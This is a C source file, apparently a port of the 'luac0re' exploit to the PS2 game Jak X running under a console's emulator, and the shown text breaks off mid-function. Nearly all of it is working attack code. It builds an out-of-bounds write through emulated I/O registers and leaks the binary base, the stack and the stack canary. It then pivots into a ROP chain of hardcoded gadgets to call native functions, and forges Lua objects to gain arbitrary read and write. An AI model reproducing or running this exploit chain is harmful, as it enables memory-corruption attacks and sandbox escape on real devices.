/* Based on original code by gezine (Luac0re: https://github.com/Gezine/Luac0re), modified. */
/* Jak X (SCUS-97429) - luac0re port. CLEAN-RETURN with the EXACT pivot of the patch (PIVOT_GADGET1/2/3, idx0),
   verified byte-by-byte against our dumps = same build. (My mistake was keeping the xchg idx5 pivot with
   the resume offsets meant for idx0.)
   Flow (like shellcode.c): detect_region -> kill_threads -> init_eboot/libc/function/r14_check -> setup_rop
   (PIVOT1/2/3) -> initialize_lua (get_userid -> mount2 -> newstate -> loadfile -> pcall) via per-call call_rop.
   PIVOT (idx0, table[0]=PIVOT1): PIVOT1 reads pivot_structure -> call PIVOT2 -> pop rcx; jmp PIVOT3 ->
   mov rsp=rop_chain; push RET; ret -> RET -> rop_chain[0]. CLEAN-RETURN: restore RBX=0x10000000,
   R14=r14_check(&canary), R15=0x10000000, RBP=saved_rbp(=leak_stack()+0x58), RSP=stack_pointer(=leak_stack()).
   LEAK eboot: partial-overwrite (1 byte handler) + cross-val + a1==a2 (IO is a counter -> table_base constant).
   [DEV]: entry name-overflow $v1->decoder@0x23f0d0->inner@0x600000; EE marker guest 0x330000.. (checker 0x8000330000..).
   Build: build.ps1 -src jakx_ultrac0re.c -addr 0x600000 -out jakx_ultrac0re ; then craft_enc. */
#include <tamtypes.h>

#define PS2_MAX_THREADS 255

#define GET_THREAD_ID_ADDR 0x00083490
#define TERMINATE_THREAD_ADDR 0x000833F0
#define DELETE_THREAD_ADDR 0x000833B0
#define REFER_THREAD_STATUS_ADDR 0x000835C0 /* syscall 0x42 (verified on the bytes) */
#define THS_RUN 0x01                        /* thread RUNNING state = OURS */

#define NCMD_COMMAND 0x1f402004
#define NCMD_STATUS 0x1f402005
#define NCMD_SEND 0x1f402005
#define SCMD_COMMAND 0x1f402016
#define SCMD_STATUS 0x1f402017
#define SCMD_SEND 0x1f402017
#define SCMD_RECV 0x1f402018
#define CMD_STATUS_EMPTY 0x40
#define CMD_STATUS_BUSY 0x80
#define BREAKOUT_BUSY_TIMEOUT 100000

#define N_STATUS_BUFFER 0xD4AA9C
#define TOFF 0x8461BC0
#define TIDX (TOFF - N_STATUS_BUFFER)
/* (IPU_RET removed: it was the IPU JIT cache = unstable; now the table[0] restore uses RET=eboot+0x4C, stable) */
#define MOV_EAX_DOUBLE_DEREF 0xc4854 /* GDD: mov rax,[rax+0x50]; mov eax,[rax+0x8bc]; ret */

/* LEAK partial-overwrite (from our dump): READ_HANDLER=eboot+0xA61B10, ret at LSB 0xC2/0xE5 in the page. */
#define READ_HANDLER 0xA61B10
#define RET_LSB_A 0xC2
#define RET_LSB_B 0xE5

#define GOT 0xcd22c0
#define LFOFF 0x54a60
#define LKGOT 0xcd1700
#define LKFOFF 0x18bf0
#define STACK_GUARD_SLOT 0xCD15F0 /* read64(eboot+0xCD15F0) = &__stack_chk_guard */

/* eboot gadget (verified) - offset; rebased in init_eboot_offsets */
#define OFF_POP_RAX 0xAC2FE
#define OFF_POP_RDI 0x6EE87
#define OFF_POP_RSI 0x77F35
#define OFF_POP_RDX 0x9BB08
#define OFF_POP_RCX 0x55293
#define OFF_POP_RBX 0x85B1
#define OFF_POP_RBP 0x79
#define OFF_POP_R14 0x77F34
#define OFF_POP_R15 0x6EE86
#define OFF_POP_RSP 0x48279
#define OFF_WRITE_RDI 0x6C1CC   /* mov [rdi], rax; ret */
#define OFF_RAX_DEREF 0xA0A794  /* mov rax, [rax]; ret -> stable read */
#define OFF_ADD_EAX_ESP 0x9B355 /* add eax, esp; ret -> leak_stack */
#define OFF_PIVOT2 0xBCC1FE     /* eboot: pop rcx; jmp [rdi-0x78] */
#define OFF_RET 0x4C            /* eboot: ret */
#define OFF_JMP_SELF 0x16281    /* eboot: jmp $ (native hang, clock stopped) */
/* libc gadget (rebased in init_libc_offsets) */
#define OFF_PIVOT1 0x2AB0  /* libc: mov rax,[rax-0x18]; mov rdi,[rbx+rax+0x40]; mov rax,[rdi]; mov rax,[rax+0x70]; call rax */
#define OFF_PIVOT3 0x9299B /* libc: mov rsp,[rdi+0xF8]; mov rcx,[rdi+0xE0]; push rcx; mov rcx,[rdi+0x60]; mov rdi,[rdi+0x48]; ret */

#define GOT_GETUID 0xcd1c38
#define GOT_MOUNT 0xcd1e40
/* lua/lualib: eboot-relative offsets, REBASED in init_eboot_offsets (+= eboot_base), luac0re style */
static u64 LUA_NEWSTATE = 0xb45190;
static u64 LUA_ALLOCATOR = 0xb52950;
static u64 LUA_LOADFILE = 0xb509e0;
static u64 LUA_PCALL = 0xb381b0;
static u64 LUA_REQUIREF = 0xB51F60;
/* primitives (setup_lua_primitives) — the ones we have already derived for Jak X */
static u64 LUA_PUSHLSTRING = 0xB45E40;
static u64 LUA_NEWTABLE = 0xB470F0;
static u64 LUA_SETGLOBAL = 0xB37C60;
/* MISSING (to derive for Jak X, do NOT copy): lua_settable, lua_gettable, fake_string_offset, fake_table_offset */
/* libraries (luaopen_*) */
static u64 LUALIB_G = 0xB5A5F0;
static u64 LUALIB_PACKAGE = 0xB72810;
static u64 LUALIB_COROUTINE = 0xB5DAC0;
static u64 LUALIB_TABLE = 0xB70B50;
static u64 LUALIB_IO = 0xB62400;
static u64 LUALIB_OS = 0xB68630;
static u64 LUALIB_STRING = 0xB69DB0;
static u64 LUALIB_MATH = 0xB66300;
static u64 LUALIB_UTF8 = 0xB594C0;
static u64 LUALIB_DEBUG = 0xB5E930;
/* lua-side pivot for call_rop_internal (cclosure): LUA_PIVOT1 = mov rax,[eboot+LUA_PIVOT_RAX]; jmp [rax+0x50] */
static u64 LUA_PIVOT1 = 0xB43D8; /* rebased in init_eboot_offsets */
static u64 LUA_PIVOT_SCRATCH = 0x1C00000;
/* fake objects for setup_lua_primitives: guest scratch, NATIVE addresses (mirror 0x8000_xxxxxx), NOT rebased */
static u64 fake_string_offset = 0x8000340000ULL;
static u64 fake_table_offset = 0x8000342000ULL;
#define L_TOP_OFFSET 0x10
/* lua 5.3 type constants */
#define LUA_TNIL 0x00
#define LUA_TNUMINT 0x13
#define LUA_TLNGSTR 0x14
#define LUA_TLCF 0x16
#define LUA_TTABLE 0x45
#define LUA_TLNGSTR_GC 0x54

#define EE 0x8000000000ULL
#define PS2_TO_NATIVE(a) (EE | (u64)(u32)(a))

typedef int (*f_get_thread_id)(void);
typedef int (*f_thr)(int);
typedef int (*f_refer)(int, void *);
static f_get_thread_id get_thread_id = 0;
static f_thr terminate_thread = 0, delete_thread = 0;
static f_refer refer_thread_status = 0;
static int is_region_usa = 1;

static u32 n_status_index = 0;
static u64 return_value = 0;
static u32 eboot_base = 0;
/* zeroed buffer (2MB) and rop_chain at the MIDPOINT, computed like luac0re (volatile: no memset, we don't have helpers.c) */
static u64 libc_base = 0, lk_base = 0, fios_base = 0;
/* sce* functions resolved from the eboot GOT (standard names like luac0re) */
static u64 sceUserServiceGetInitialUser = 0, sceSaveDataMount2 = 0;
static u64 sceKernelOpen = 0, sceKernelRead = 0, sceKernelWrite = 0, sceKernelClose = 0;
static u64 sceKernelStat = 0, sceKernelUsleep = 0;
static u64 sceMsgDialogInitialize = 0, sceMsgDialogOpen = 0, sceMsgDialogTerminate = 0;
static u64 sceCommonDialogInitialize = 0, sceCommonDialogTerminate = 0;
static u32 user_id = 0; /* filled by get_userid(), used by the mount */
static u64 r14_check = 0, stack_pointer = 0, saved_rbp = 0;

static u64 POP_RAX = OFF_POP_RAX, POP_RDI = OFF_POP_RDI, POP_RSI = OFF_POP_RSI, POP_RDX = OFF_POP_RDX,
           POP_RCX = OFF_POP_RCX, POP_RBX = OFF_POP_RBX, POP_RBP = OFF_POP_RBP, POP_R14 = OFF_POP_R14,
           POP_R15 = OFF_POP_R15, POP_RSP = OFF_POP_RSP, WRITE_RDI = OFF_WRITE_RDI, RAX_DEREF = OFF_RAX_DEREF,
           ADD_EAX_ESP = OFF_ADD_EAX_ESP, PIVOT2 = OFF_PIVOT2, RET = OFF_RET, JMP_SELF = OFF_JMP_SELF,
           PIVOT1 = OFF_PIVOT1, PIVOT3 = OFF_PIVOT3;

static void wstr(u32 addr, const char *s)
{
    volatile char *p = (volatile char *)addr;
    int i = 0;
    while (s[i])
    {
        p[i] = s[i];
        i++;
    }
    p[i] = 0;
}
static volatile u32 *io = (volatile u32 *)0x10000000;

static void detect_region(void)
{
    volatile u8 *a = (volatile u8 *)GET_THREAD_ID_ADDR;
    if (a[0] == 0x2F && a[1] == 0x00 && a[2] == 0x03 && a[3] == 0x24 && a[4] == 0x0C && a[5] == 0x00 && a[6] == 0x00 && a[7] == 0x00)
    {
        is_region_usa = 1;
        get_thread_id = (f_get_thread_id)GET_THREAD_ID_ADDR;
        terminate_thread = (f_thr)TERMINATE_THREAD_ADDR;
        delete_thread = (f_thr)DELETE_THREAD_ADDR;
        refer_thread_status = (f_refer)REFER_THREAD_STATUS_ADDR;
    }
    else
    {
        is_region_usa = 0;
        get_thread_id = 0;
        terminate_thread = 0;
        delete_thread = 0;
        refer_thread_status = 0;
    }
}
static int g_kt_mytid = -1;   /* diag: our tid (get_thread_id) */
static int g_kt_killed = -1;  /* diag: how many REAL threads terminated (terminate returns THID>=0) */
static int g_kt_recheck = -1; /* diag: how many still terminable in the 2nd pass (MUST be 0 = dead) */
/* kill_threads luac0re style (kernel stub via pointers). terminate returns the THID (>=0) on real threads
   (status READY/WAIT), -1 on FREE/DORMANT/self. I count the successes (>=0) = CONFIRMATION, 2nd pass: the killed ones now
   return -1 -> recheck=0. (kernel: handler 0x80003df8, jump-table status 0x80013500, TCB 0x80018008.) */
static void kill_threads(void)
{
    if (!get_thread_id || !terminate_thread || !delete_thread)
        return;
    int mytid = (int)get_thread_id();
    g_kt_mytid = mytid;
    int killed = 0, recheck = 0;
    for (int i = 1; i < PS2_MAX_THREADS; i++)
    {
        if (i == mytid)
            continue;
        if (terminate_thread(i) >= 0) /* >=0 (THID) = real thread terminated */
            killed++;
        delete_thread(i);
    }
    for (int i = 1; i < PS2_MAX_THREADS; i++) /* 2nd pass: the killed ones now return -1 */
    {
        if (i == mytid)
            continue;
        if (terminate_thread(i) >= 0)
            recheck++;
    }
    g_kt_killed = killed;
    g_kt_recheck = recheck;
}

/* ===== OOB primitive ===== */
static void reset_s_status_index(void)
{
    *(volatile u8 *)SCMD_COMMAND = 0;
    int i = 0;
    while ((*(volatile u8 *)SCMD_STATUS) & CMD_STATUS_BUSY)
    {
        if (++i > BREAKOUT_BUSY_TIMEOUT)
            break;
    }
    i = 0;
    while (!((*(volatile u8 *)SCMD_STATUS) & CMD_STATUS_EMPTY))
    {
        volatile u8 r = *(volatile u8 *)SCMD_RECV;
        (void)r;
        if (++i > BREAKOUT_BUSY_TIMEOUT)
            break;
    }
}
static void reset_n_status_index(void)
{
    *(volatile u8 *)NCMD_COMMAND = 0;
    int i = 0;
    while ((*(volatile u8 *)NCMD_STATUS) & CMD_STATUS_BUSY)
    {
        if (++i > BREAKOUT_BUSY_TIMEOUT)
            break;
    }
    n_status_index = 0;
}
static void set_oob_index(u32 index)
{
    if (n_status_index == index)
        return;
    reset_n_status_index();
    reset_s_status_index();
    for (int i = 0; i < 0x70; i++)
        *(volatile u8 *)SCMD_SEND = 0;
    for (int i = 0; i < 4; i++)
        *(volatile u8 *)SCMD_SEND = (u8)(index >> (i * 8));
    n_status_index = index;
}
static void write_oob8(u32 offset, u8 value)
{
    set_oob_index(offset - N_STATUS_BUFFER);
    *(volatile u8 *)NCMD_SEND = value;
    n_status_index++;
}
static void write_oob64(u32 offset, u64 value)
{
    for (int i = 0; i < 8; i++)
        write_oob8(offset + i, (u8)(value >> (i * 8)));
}

static u32 read32_unstable(u64 target_addr)
{
    write_oob64(N_STATUS_BUFFER + TIDX + 0x50, target_addr - 0x8bc);
    write_oob64(N_STATUS_BUFFER + TIDX, (u64)(eboot_base + MOV_EAX_DOUBLE_DEREF));
    u32 retval = *io;
    write_oob64(N_STATUS_BUFFER + TIDX, RET); /* restore to a STABLE ret (eboot+0x4C), NOT IPU_RET (unstable JIT cache) */
    return retval;
}
static u64 read64_unstable(u64 target_addr)
{
    u64 prev = 0;
    for (int i = 0; i < 32; i++)
    {
        reset_n_status_index();
        reset_s_status_index();
        u32 low = read32_unstable(target_addr);
        u32 high = read32_unstable(target_addr + 4);
        u64 v = ((u64)high << 32) | low;
        if (v != 0 && (u32)(v >> 32) < 0x100u)
        {
            if (v == prev)
                return v;
            prev = v;
        }
    }
    return prev;
}

/* leak eboot: partial-overwrite + cross-val + a1==a2 (IO is a counter -> table_base is CONSTANT) */
static u32 leak1_raw(u8 lsb)
{
    reset_n_status_index();
    reset_s_status_index();
    write_oob8(N_STATUS_BUFFER + TIDX, lsb);
    return *io;
}
static u32 leak_eboot(void)
{
    /* Robustness: besides the per-round check (a1==a2==b constant & != counter), I require that TWO
       SEPARATE rounds give the SAME eboot -> a transient OOB glitch (one-off wrong value) does not
       repeat identically -> no wrong-accept that hangs init_libc. If it does not converge in 64 rounds -> 0 (clean fail). */
    u32 cand = 0;
    int hits = 0;
    for (int r = 0; r < 64; r++)
    {
        u32 a1 = leak1_raw(RET_LSB_A);
        u32 b = leak1_raw(RET_LSB_B);
        u32 vio = leak1_raw(READ_HANDLER & 0xff);
        u32 a2 = leak1_raw(RET_LSB_A);
        u32 e = a1 - TOFF;
        if (!(a1 == a2 && a1 == b && a1 != vio && e != 0 && (e & 0xfff) == 0 && e < 0x80000000u && e > 0x01000000u))
            continue;
        if (e == cand)
        {
            if (++hits >= 1)
                return e;
        } /* 2 separate rounds agree -> accept */
        else
        {
            cand = e;
            hits = 0;
        }
    }
    return 0;
}
static u64 leak_stack(void)
{
    /* PORTED from luac0re as-is: single-shot, no loop/reset/retry/validity-check.
       Writes ADD_EAX_ESP into table[0] (= TOFF), triggers *io, esp = result - (eboot_base+TOFF),
       restores the read handler. Jak X offsets: TOFF, ADD_EAX_ESP, READ_HANDLER. */
    write_oob64(N_STATUS_BUFFER + TIDX, ADD_EAX_ESP);
    u32 result = *io;
    u32 base = (u32)(eboot_base + TOFF);
    u32 esp = result - base;
    write_oob64(N_STATUS_BUFFER + TIDX, eboot_base + READ_HANDLER); /* restore read handler (like luac0re) */
    return ((u64)esp | 0x700000000ULL);
}

static void init_eboot_offsets(void)
{
    eboot_base = leak_eboot();
    POP_RAX += eboot_base;
    POP_RDI += eboot_base;
    POP_RSI += eboot_base;
    POP_RDX += eboot_base;
    POP_RCX += eboot_base;
    POP_RBX += eboot_base;
    POP_RBP += eboot_base;
    POP_R14 += eboot_base;
    POP_R15 += eboot_base;
    POP_RSP += eboot_base;
    WRITE_RDI += eboot_base;
    RAX_DEREF += eboot_base;
    ADD_EAX_ESP += eboot_base;
    PIVOT2 += eboot_base;
    RET += eboot_base;
    JMP_SELF += eboot_base;

    /* lua/lualib (same eboot) — rebased here like luac0re */
    LUA_NEWSTATE += eboot_base;
    LUA_ALLOCATOR += eboot_base;
    LUA_REQUIREF += eboot_base;
    LUA_LOADFILE += eboot_base;
    LUA_PCALL += eboot_base;

    LUALIB_G += eboot_base;
    LUALIB_PACKAGE += eboot_base;
    LUALIB_COROUTINE += eboot_base;
    LUALIB_TABLE += eboot_base;
    LUALIB_IO += eboot_base;
    LUALIB_OS += eboot_base;
    LUALIB_STRING += eboot_base;
    LUALIB_MATH += eboot_base;
    LUALIB_UTF8 += eboot_base;
    LUALIB_DEBUG += eboot_base;

    /* primitives (setup_lua_primitives) */
    LUA_PUSHLSTRING += eboot_base;
    LUA_NEWTABLE += eboot_base;
    LUA_SETGLOBAL += eboot_base;
    LUA_PIVOT1 += eboot_base;        /* cclosure 'call_rop_internal' */
    LUA_PIVOT_SCRATCH += eboot_base; /* lua-side scratch for the cclosure pivot (eboot-relative, like luac0re) */
}
static void init_libc_offsets(void)
{
    libc_base = read64_unstable(eboot_base + GOT) - LFOFF;
    lk_base = read64_unstable(eboot_base + LKGOT) - LKFOFF;
    PIVOT1 += libc_base;
    PIVOT3 += libc_base;
}
static void init_r14_check(void)
{
    r14_check = read64_unstable(eboot_base + STACK_GUARD_SLOT);
}

/* ===== setup_rop: pivot PIVOT1->2->3 (idx0), layout DERIVED from the gadgets (not copied) =====
   Chain: dispatch does call [table[0]]=PIVOT1 (rax=table_base, rbx=0x10000000).
   PIVOT1: rax=[table-0x18]=V; rdi=[0x10000000+V+0x40]; rax=[rdi]; rax=[rax+0x70]; call rax.
   PIVOT2: pop rcx; jmp [rdi-0x78].
   PIVOT3: mov rsp,[rdi+0xF8]; mov rcx,[rdi+0xE0]; push rcx; ...; ret.
   I choose rdi = pivot_struct + 0xa0: the '0xa0' must be >= 0x78 because PIVOT2 does jmp [rdi-0x78] and that
   field must fall INSIDE the buffer (with rdi=+0x20 it would be pivot-0x58 = invalid). Each field below is
   rdi ± the displacement of the gadget that reads it. */
static void arm_pivot_table0(void) { write_oob64(TOFF, PIVOT1); } /* table[0]=PIVOT1 (leak_stack clobbers it) */

static u64 *rop_chain_buffer = (u64 *)0x500000; // PS2 memory scratch
static u64 *rop_chain;
static u8 pivot_structure[512];

static void setup_rop(void)
{
    /* leak the dispatcher stack HERE (eager, like luac0re — no longer lazy in call_rop). JAK X offsets:
       stack_pointer = leak_stack() RAW, saved_rbp = sp + 0x58 (NOT the -0x100/+0x18 of SW Racer Revenge:
       the dispatcher frame is different per title, like the stack-guard). */
    stack_pointer = leak_stack();
    saved_rbp = stack_pointer + 0x58;
    /* luac0re: zeroes 2MB 0x500000-0x700000 from the EE side -> WRITABLE pages for the native stack of the
       deep lua calls (grows down from the midpoint in the zeroed block). VERIFIED. */
    for (int i = 0; i < 0x40000; i++)
        rop_chain_buffer[i] = 0;
    for (int i = 0; i < 512; i++)
        pivot_structure[i] = 0;

    rop_chain = rop_chain_buffer + 0x20000; /* midpoint = base + 0x20000*8 = 0x500000+0x100000 = 0x600000 (like luac0re) */
    u64 pivot_struct_native = PS2_TO_NATIVE((u32)pivot_structure);
    u64 rop_chain_native = PS2_TO_NATIVE((u32)rop_chain);

    u32 rdi = 0xa0; /* offset (in pivot_struct) that PIVOT1 makes rdi point to */
    /* PIVOT1 step2: rdi=[0x10000000+V+0x40]. I choose V such that 0x10000000+V+0x40 = ps+0x80 -> rdi=[ps+0x80].
       rbx can be ..00 or ..10 (alignment) -> I set both entries [ps+0x80] and [ps+0x90]. */
    write_oob64(TOFF - 0x18, (pivot_struct_native + 0x80) - 0x10000040);
    *(u64 *)(pivot_structure + 0x80) = pivot_struct_native + rdi;
    *(u64 *)(pivot_structure + 0x90) = pivot_struct_native + rdi;
    /* PIVOT1 step3: rax=[rdi]; rax=[rax+0x70]; call rax -> needs [rdi]=rdi and [rdi+0x70]=PIVOT2 */
    *(u64 *)(pivot_structure + rdi) = pivot_struct_native + rdi; /* [rdi] = rdi */
    *(u64 *)(pivot_structure + rdi + 0x70) = PIVOT2;             /* [rdi+0x70] -> call PIVOT2 */
    /* PIVOT2: jmp [rdi-0x78] -> PIVOT3 */
    *(u64 *)(pivot_structure + rdi - 0x78) = PIVOT3;
    /* PIVOT3: rsp=[rdi+0xF8]=rop_chain ; push [rdi+0xE0]=RET */
    *(u64 *)(pivot_structure + rdi + 0xF8) = rop_chain_native;
    *(u64 *)(pivot_structure + rdi + 0xE0) = RET;
    arm_pivot_table0(); /* table[0] = PIVOT1 ; trigger via *io at 0x10000000 (idx0) */
}

/* ===== call_rop (clean-return DERIVED from our dump of the dispatcher stack) =====
   From the diag: handler entry rsp = leak_stack()+0x40, and [esp+0x40]=eboot+0xa5b5d0 = the dispatcher return
   (pushed by its 'call [table[0]]'). So the clean-return = just POP_RSP=esp+0x40 ; ret -> resumes the
   dispatcher post-handler. rbx/rbp/r14/r15 are callee-saved PRESERVED by the pivot+chain = the dispatcher
   values -> do NOT restore them (it was 0x10000000 that broke them). leak_stack measured HERE (same depth),
   only once (the native stack is constant in the run). */
static int call_idx = 0; /* DIAG: call_rop counter (0=getuid,1=mount,2=newstate,3=loadfile0,4=pcall0,...) */
static u64 call_rop_full(u64 address, u64 rax, u64 a1, u64 a2, u64 a3, u64 a4)
{
    /* stack_pointer/saved_rbp + arm pivot now done in setup_rop (eager, like luac0re) -> nothing lazy here */
    volatile u64 *rc = rop_chain;

    int i = 0;
    rc[i++] = POP_RAX;
    rc[i++] = rax;
    rc[i++] = POP_RDI;
    rc[i++] = a1;
    rc[i++] = POP_RSI;
    rc[i++] = a2;
    rc[i++] = POP_RDX;
    rc[i++] = a3;
    rc[i++] = POP_RCX;
    rc[i++] = a4;

    rc[i++] = address;

    rc[i++] = POP_RDI;
    rc[i++] = PS2_TO_NATIVE((u32)&return_value);
    rc[i++] = WRITE_RDI;

    /* FULL RESTORE (luac0re call_rop_full, VERIFIED): goes TOGETHER with setup_rop midpoint+zeroing and
       stack_pointer RAW. RBX/R15=0x10000000, R14=r14_check, RBP=saved_rbp, RSP=stack_pointer. */
    rc[i++] = POP_RBX;
    rc[i++] = 0x10000000;
    rc[i++] = POP_R14;
    rc[i++] = r14_check;
    rc[i++] = POP_R15;
    rc[i++] = 0x10000000;
    rc[i++] = POP_RBP;
    rc[i++] = saved_rbp;
    rc[i++] = POP_RSP;
    rc[i++] = stack_pointer;

    (void)*io; /* trigger idx0 -> PIVOT1 -> rop_chain -> clean-return */

    return return_value;
}
#define call_rop(addr, ...) call_rop_helper(addr, ##__VA_ARGS__, 0, 0, 0, 0, 0)
#define call_rop_helper(addr, rax, a1, a2, a3, a4, ...) call_rop_full(addr, rax, a1, a2, a3, a4)
/* ===== STABLE r/w primitives (via clean-return) — foundations of Phase B =====
   read64: rax=address -> RAX_DEREF (mov rax,[rax]) -> rax=[address].
   write64: rax=value, rdi=address -> WRITE_RDI (mov [rdi],rax) -> [address]=value.
   write8/16/32: read-modify-write (the gadgets write 64 bits). */
static u64 read64(u64 address) { return call_rop(RAX_DEREF, address); }
static u32 read32(u64 address) { return (u32)read64(address); }
static u16 read16(u64 address) __attribute__((unused));
static u16 read16(u64 address) { return (u16)read64(address); }
static u8 read8(u64 address) __attribute__((unused));
static u8 read8(u64 address) { return (u8)read64(address); }
static void write64(u64 address, u64 value) { call_rop(WRITE_RDI, value, address); }
static void write8(u64 address, u8 value)
{
    u64 c = read64(address);
    write64(address, (c & ~0xFFULL) | value);
}
static void write16(u64 address, u16 value) __attribute__((unused));
static void write16(u64 address, u16 value)
{
    u64 c = read64(address);
    write64(address, (c & ~0xFFFFULL) | value);
}
static void write32(u64 address, u32 value)
{
    u64 c = read64(address);
    write64(address, (c & ~0xFFFFFFFFULL) | value);
}

/* Jak X eboot GOT via STABLE read64 — called AFTER setup_rop (clean-return ready), like luac0re.
   Defined HERE (after read64/call_rop) so no forward declaration. Standard names.
   getuid 0xCD1C38 and mount 0xCD1E40 verified (formerly GOT_GETUID/GOT_MOUNT); the others are adjacent slots. */
static void init_function_offsets(void)
{
    sceKernelWrite = read64(eboot_base + 0xCD17F0);
    sceKernelOpen = read64(eboot_base + 0xCD1800);
    sceKernelClose = read64(eboot_base + 0xCD1808);
    sceKernelRead = read64(eboot_base + 0xCD1810);
    sceKernelStat = read64(eboot_base + 0xCD1820);
    sceKernelUsleep = read64(eboot_base + 0xCD18B0);
    sceCommonDialogInitialize = read64(eboot_base + 0xCD1BB8);
    sceCommonDialogTerminate = sceCommonDialogInitialize + 0x70;
    sceUserServiceGetInitialUser = read64(eboot_base + 0xCD1C38);
    sceMsgDialogInitialize = read64(eboot_base + 0xCD1C48);
    sceSaveDataMount2 = read64(eboot_base + 0xCD1E40);
    sceMsgDialogOpen = read64(eboot_base + 0xCD1EB0);
    sceMsgDialogTerminate = read64(eboot_base + 0xCD1ED8);
}

/* fios_base (libSceFios2) — like luac0re: deref of a libc slot toward sceFiosDeallocatePassthruFH minus
   its offset in the fios module. Jak X offsets (our libc differs from SW: 0x2AB0/0x9299B vs 0x5a070). */
static void init_fios_offsets(void)
{
    fios_base = read64(libc_base + 0xDBDD8) - 0xD490;
}

/* get_userid (like luac0re): writes the initial user id into the global user_id (via &user_id, native mirror) */
static void get_userid(void)
{
    volatile u32 uid = 0;
    call_rop(sceUserServiceGetInitialUser, 0, PS2_TO_NATIVE((u32)(u64)&uid));
    user_id = (int)uid;
    *(volatile u32 *)0x00330800u = (u32)user_id; /* exposed to Lua at guest 0x330800 (calling it from Lua blocks) -> USER_ID for show_dialog */
}

/* send_notification (luac0re replica): builds the notification struct in a scratch and writes it to
   /dev/notification0 (open O_WRONLY -> write -> close). Buffer 0xc30 at 0x331000 (free scratch). */
static void send_notification(const char *text)
{
    const u64 notify_buffer_size = 0xc30;
    u8 notify_buffer[0xc30];

    for (int i = 0; i < notify_buffer_size; i++)
    {
        notify_buffer[i] = 0;
    }

    // Setup notification structure
    *(u32 *)&notify_buffer[0x0] = 0;           // type
    *(u32 *)&notify_buffer[0x28] = 0;          // unk3
    *(u32 *)&notify_buffer[0x2c] = 1;          // use_icon_image_uri
    *(u32 *)&notify_buffer[0x10] = 0xffffffff; // target_id (-1 as unsigned)

    // Write message at offset 0x2D
    int i = 0;
    while (text[i] != '\0' && i < 0x3FE)
    {
        notify_buffer[0x2D + i] = text[i];
        i++;
    }
    notify_buffer[0x2D + i] = '\0';

    // Write icon URI at offset 0x42D
    const char *icon_uri = "cxml://psnotification/tex_icon_system";
    i = 0;
    while (icon_uri[i] != '\0')
    {
        notify_buffer[0x42D + i] = icon_uri[i];
        i++;
    }
    notify_buffer[0x42D + i] = '\0';

    static char dev_path[] = "/dev/notification0";

    u64 fd = call_rop(sceKernelOpen, 0,
                      PS2_TO_NATIVE((u32)dev_path),
                      0x0001, // O_WRONLY
                      0);

    call_rop(sceKernelWrite, 0,
             fd,
             PS2_TO_NATIVE((u32)notify_buffer),
             notify_buffer_size);

    call_rop(sceKernelClose, 0, fd);
}

/* mount_savedata_readonly: mounts SCUS-97429 read-only with RETRY. SIMPLE VERSION (test): no
   send_notification nor stat/usleep — they were blocking I/O that breaks our clean-return (resume rip=0).
   To reintroduce once we solve the I/O via clean-return. */
static int mount_savedata_readonly(void)
{
    /* LOCAL buffers on the STACK (native mirror PRESENT), NOT fixed scratch */
    u8 dir_name[32], mount_params[128], mount_result[128];
    for (int i = 0; i < 32; i++)
        dir_name[i] = 0;
    for (int i = 0; i < 128; i++)
    {
        mount_params[i] = 0;
        mount_result[i] = 0;
    }
    const char *sd = "SCUS-97429";
    for (int i = 0; sd[i] != '\0' && i < 31; i++)
        dir_name[i] = sd[i];
    *(u32 *)&mount_params[0x00] = (u32)user_id;
    *(u64 *)&mount_params[0x08] = PS2_TO_NATIVE((u32)(u64)dir_name);
    *(u64 *)&mount_params[0x10] = 32768ULL;
    *(u32 *)&mount_params[0x18] = 1; /* read-only */
    for (int a = 0; a < 10; a++)
    {
        u64 ret = call_rop(sceSaveDataMount2, 0, PS2_TO_NATIVE((u32)(u64)mount_params), PS2_TO_NATIVE((u32)(u64)mount_result));
        if (ret == 0)
            return 0;
    }
    return -1;
}

/* r/w self-test via clean-return: writes/reads a native scratch (mirror of 0x335000) */
static void test_rw(void)
{
    u64 S = PS2_TO_NATIVE(0x00335000u);
    write64(S, 0x1122334455667788ULL);
    write32(S, 0xAABBCCDDu);
    write8(S, 0x42);
}

/* ===== DIAGNOSTIC: dump of the native dispatcher frame at the trigger =====
   The chain runs with the LIVE frame (the pivot doesn't touch the native stack at esp). I read [esp-0x40 .. esp+0x150]
   (50 u64 slots) via mov rax,[rax] and save them to guest 0x335000+. Then jmp$ (no resume -> no crash).
   THIS WAY WE SEE: where the JIT return is (0x900fxxxx), the saved callee-saved, the real offset of the return
   relative to leak_stack(). No patch: derived from our live execution. */
static void diag_stackscan(void)
{
    u64 esp = leak_stack(); /* MEASURED HERE = same depth as the trigger below (LIVE frame, not skewed) */
    arm_pivot_table0();     /* leak_stack clobbered table[0] -> re-arm PIVOT1 */
    volatile u64 *rc = rop_chain;
    int i = 0;
    u64 lo = esp - 0x40;
    for (int j = 0; j < 50; j++)
    {
        rc[i++] = POP_RAX;
        rc[i++] = lo + (u64)(j * 8);
        rc[i++] = RAX_DEREF; /* rax = [esp-0x40 + j*8] */
        rc[i++] = POP_RDI;
        rc[i++] = PS2_TO_NATIVE(0x00335000u + (u32)(j * 8));
        rc[i++] = WRITE_RDI; /* save to 0x335000 + j*8 */
    }
    rc[i++] = POP_RAX;
    rc[i++] = 0x0D0E5CA4ULL;
    rc[i++] = POP_RDI;
    rc[i++] = PS2_TO_NATIVE(0x00330078u);
    rc[i++] = WRITE_RDI; /* 0x78 = dump completed */
    rc[i++] = JMP_SELF;  /* native hang (clock stopped) */
    (void)*io;
}

/* === HELPER for setup_lua_primitives (port from the original luac0re, same logic) === */
static void lua_push_tvalue(u64 L, u64 value_ptr, u32 type_tag)
{
    u64 top = read64(L + L_TOP_OFFSET);
    write64(top + 0x00, value_ptr);
    write32(top + 0x08, type_tag);
    write64(L + L_TOP_OFFSET, top + 0x10); /* TValue = 16 bytes */
}
static void lua_push_integer(u64 L, u64 v) { lua_push_tvalue(L, v, LUA_TNUMINT); }
static u64 create_fake_string(void)
{
    u64 s = fake_string_offset;
    write64(s + 0x00, 0);                     /* next = NULL */
    write8(s + 0x08, 0x14);                   /* tt = LUA_TLNGSTR */
    write8(s + 0x09, 0);                      /* marked */
    write8(s + 0x0A, 0);                      /* extra */
    write8(s + 0x0B, 0xFF);                   /* shrlen */
    write32(s + 0x0C, 0);                     /* hash */
    write64(s + 0x10, 0x7FFFFFFFFFFFFFFFULL); /* lnglen = max -> arbitrary read */
    return s;
}
static void lua_pushcclosure(u64 L, u64 fn)
{
    u64 top = read64(L + L_TOP_OFFSET);
    write64(top + 0x00, fn);
    write32(top + 0x08, LUA_TLCF); /* 0x16 */
    write32(top + 0x0C, 0);
